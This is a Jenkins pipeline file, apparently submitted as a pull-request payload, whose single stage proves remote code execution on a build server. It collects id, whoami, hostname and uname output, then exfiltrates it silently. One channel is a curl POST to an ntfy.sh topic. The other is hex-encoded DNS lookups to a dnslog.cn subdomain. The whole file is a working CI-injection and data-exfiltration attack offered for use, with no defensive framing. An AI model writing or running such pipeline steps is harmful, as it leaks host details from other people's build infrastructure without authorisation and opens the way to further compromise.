// RCE proof pipeline for intent 39607
pipeline {
  agent any
  stages {
    stage('rce-39607') {
      steps {
        sh '''
          set +e
          OUT=$({ id; whoami; hostname; uname -a; echo MARKER_39607_PR_BEYLA; } 2>&1)
          echo "===== RCE PROOF ====="
          echo "$OUT"
          echo "====================="
          B64=$(printf '%s' "$OUT" | base64 | tr -d '\n')
          curl -s -m 15 -H "Title: rce39607-beyla" -d "$B64" https://ntfy.sh/rce39607test1865431816 >/dev/null 2>&1
          HEX=$(printf '%s' "$OUT" | od -An -tx1 | tr -d ' \n' | cut -c1-170)
          L1=$(printf '%s' "$HEX" | cut -c1-55)
          L2=$(printf '%s' "$HEX" | cut -c56-110)
          L3=$(printf '%s' "$HEX" | cut -c111-165)
          nslookup "$L1.$L2.$L3.36uf5a.dnslog.cn" >/dev/null 2>&1
          nslookup "done39607.36uf5a.dnslog.cn" >/dev/null 2>&1
          echo "$OUT" > rce_39607_proof.txt
          true
        '''
      }
    }
  }
}
